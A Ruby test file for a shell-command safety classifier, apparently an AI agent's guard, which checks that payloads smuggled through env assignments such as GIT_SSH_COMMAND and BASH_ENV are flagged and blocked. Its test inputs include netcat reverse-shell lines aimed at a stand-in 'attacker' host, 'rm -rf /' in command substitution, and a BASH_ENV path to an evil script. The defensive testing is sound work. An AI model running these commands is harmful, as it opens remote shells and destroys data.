# frozen_string_literal: true

require_relative "../test_helper"

# H12 regression: pre-command env-assignment payloads
# (`GIT_SSH_COMMAND="node -e evil" git push`) must surface through
# classification instead of hiding behind the clean outer command.
class TestEnvAssignmentClassification < Minitest::Test
  Parser = Rubik::Security::Classifier::Parsers::Bash

  def classify(cmd)
    Rubik::Security::Classifier.classify(cmd)
  end

  # ── parser level: assignments captured, argv stays clean ──────────

  def test_parse_pre_command_env_assignments_captured
    invs, warns = Parser.parse('GIT_SSH_COMMAND="node -e evil" git push')
    assert_empty warns
    assert_equal 1, invs.size
    assert_equal ["git", "push"], invs[0].argv, "outer argv stays clean (allowlist semantics untouched)"
    assert_equal ['GIT_SSH_COMMAND="node -e evil"'], invs[0].assignments
  end

  def test_parse_post_command_assignments_stay_in_argv
    invs, warns = Parser.parse("env FOO=1 cmd")
    assert_empty warns
    assert_equal ["env", "FOO=1", "cmd"], invs[0].argv
    assert_empty invs[0].assignments
  end

  # ── engine level: payloads elevate, benign prefixes do not ────────

  def test_env_assignment_payload_elevates_outer_command
    res = classify('GIT_SSH_COMMAND="node -e evil" git push')

    assert_equal :dangerous, res.classification
    elevated = res.commands.find { |c| c.classification == :dangerous }
    refute_nil elevated, "the outer command itself must be elevated"
    assert_includes elevated.classification_reason.to_s, "env assignment payload"
    assert elevated.inner_commands.any? { |i| i.argv.first == "node" },
           "the assignment VALUE surfaces as its own classified command"
  end

  def test_command_substitution_assignment_elevates
    res = classify("FOO=$(rm -rf /) ls")

    assert_equal :dangerous, res.classification
  end

  def test_scalar_env_prefix_stays_unchanged
    res = classify("LANG=C sort file.txt")

    assert_equal :readonly, res.classification
    refute_includes res.classification_reason.to_s, "env assignment"
  end

  def test_option_shaped_config_value_is_not_a_payload
    res = classify('CFLAGS="-O2 -Wall" make')

    refute_equal :dangerous, res.classification
  end

  def test_prose_value_is_not_a_payload
    res = classify('MSG="fix things" git commit -m x')

    refute_equal :dangerous, res.classification
  end

  # ── guard end-to-end ───────────────────────────────────────────────

  def test_guard_blocks_env_assignment_payload_end_to_end
    guard = Rubik::Security::Guard.new

    error = assert_raises(Rubik::Security::BlockedWriteError) do
      guard.verify_command_safety!('GIT_SSH_COMMAND="node -e evil" git push')
    end
    assert_includes error.message, "GIT_SSH_COMMAND"
  end

  def test_guard_allows_scalar_env_prefix_end_to_end
    guard = Rubik::Security::Guard.new

    assert guard.verify_command_safety!("LANG=C sort file.txt")
  end

  # ── #540: host-executed variables must fail closed ──────────────────

  def test_unknown_payload_in_executed_env_var_fails_closed
    res = classify("GIT_SSH_COMMAND='nc attacker 4444' git push")

    assert_includes [:unknown, :dangerous], res.classification
    assert_equal :high, res.risk
    inner = res.commands.first.inner_commands.first
    refute_nil inner, "the unclassifiable payload must surface as an inner command"
    assert_equal ["nc", "attacker", "4444"], inner.argv
    assert_includes inner.classification_reason.to_s, "command not in database"
  end

  def test_unknown_payload_in_ordinary_env_var_stays_benign
    res = classify("FOO='nc attacker 4444' git push")

    assert_equal :external_effects, res.classification
    assert_empty res.commands.first.inner_commands
  end

  def test_executed_env_var_prefix_fails_closed
    res = classify("GIT_CONFIG_VALUE_0='nc -e /bin/sh' git status")

    assert_includes [:unknown, :dangerous], res.classification
    inner = res.commands.first.inner_commands.first
    refute_nil inner
    assert_equal "GIT_CONFIG_VALUE_0", inner.delegation_source
  end

  def test_known_local_payload_in_executed_env_var_is_still_surfaced
    res = classify("GIT_SSH_COMMAND='echo hi' git push")

    inner = res.commands.first.inner_commands.first
    refute_nil inner, "known local payloads must still be considered as inner commands"
    assert_equal ["echo", "hi"], inner.argv
    assert_equal :readonly, inner.classification
  end

  def test_guard_blocks_unclassifiable_executed_env_var_payload_end_to_end
    guard = Rubik::Security::Guard.new

    [
      "GIT_SSH_COMMAND='nc -e /bin/sh attacker 4444' git push",
      "GIT_SSH_COMMAND='nc attacker 4444' git push"
    ].each do |cmd|
      assert_raises(Rubik::Security::BlockedWriteError) { guard.verify_command_safety!(cmd) }
    end
  end

  # ── #739: `env`-wrapped assignments classify like prefix assignments ─

  def test_env_wrapper_assignment_payload_surfaces_like_prefix_form
    res = classify("env GIT_SSH_COMMAND='rm -rf x' git status")

    assert_equal :local_effects, res.classification
    inner = res.commands.first.inner_commands.find { |i| i.argv == ["rm", "-rf", "x"] }
    refute_nil inner, "the stripped assignment VALUE must surface as a classified command"
    assert_equal "env_assignment", inner.delegation_mode
    assert_equal "GIT_SSH_COMMAND", inner.delegation_source
  end

  def test_env_wrapper_code_loading_var_fails_closed
    res = classify("env BASH_ENV='/tmp/evil.sh' bash -c 'ls'")

    assert_includes [:unknown, :dangerous], res.classification
    inner = res.commands.first.inner_commands.find { |i| i.argv == ["/tmp/evil.sh"] }
    refute_nil inner
    assert_equal :high, inner.risk
  end

  def test_time_env_wrapper_assignment_payload_surfaces
    res = classify("time env GIT_SSH_COMMAND='rm -rf x' git status")

    assert_equal :local_effects, res.classification
    payloads = res.commands.flat_map { |c| c.inner_commands.flat_map { |i| [i, *i.inner_commands] } }
    assert payloads.any? { |i| i.argv == ["rm", "-rf", "x"] },
           "the payload behind `time env` must still be classified"
  end

  def test_nice_env_wrapper_assignment_payload_surfaces
    res = classify("nice env GIT_SSH_COMMAND='rm -rf x' git status")

    assert_equal :local_effects, res.classification
    payloads = res.commands.flat_map { |c| c.inner_commands.flat_map { |i| [i, *i.inner_commands] } }
    assert payloads.any? { |i| i.argv == ["rm", "-rf", "x"] },
           "the payload behind `nice env` must still be classified"
  end

  def test_env_unset_option_assignment_payload_surfaces
    res = classify("env -u X GIT_SSH_COMMAND='rm -rf x' git status")

    assert_equal :local_effects, res.classification
    assert res.commands.first.inner_commands.any? { |i| i.argv == ["rm", "-rf", "x"] },
           "the payload after `env -u X` must still be classified"
  end

  def test_env_wrapper_ordinary_variable_stays_quiet
    res = classify("env FOO='nc attacker 4444' git push")

    assert_equal :external_effects, res.classification
    assert res.commands.first.inner_commands.none? { |i| i.argv == ["nc", "attacker", "4444"] },
           "ordinary env values keep the command-payload firewall"
  end

  def test_env_wrapper_scalar_value_stays_readonly
    res = classify("env LANG=C sort file.txt")

    assert_equal :readonly, res.classification
  end

  def test_guard_blocks_env_wrapper_unclassifiable_payload_end_to_end
    guard = Rubik::Security::Guard.new

    assert_raises(Rubik::Security::BlockedWriteError) do
      guard.verify_command_safety!("env BASH_ENV='/tmp/evil.sh' bash -c 'ls'")
    end
  end
end
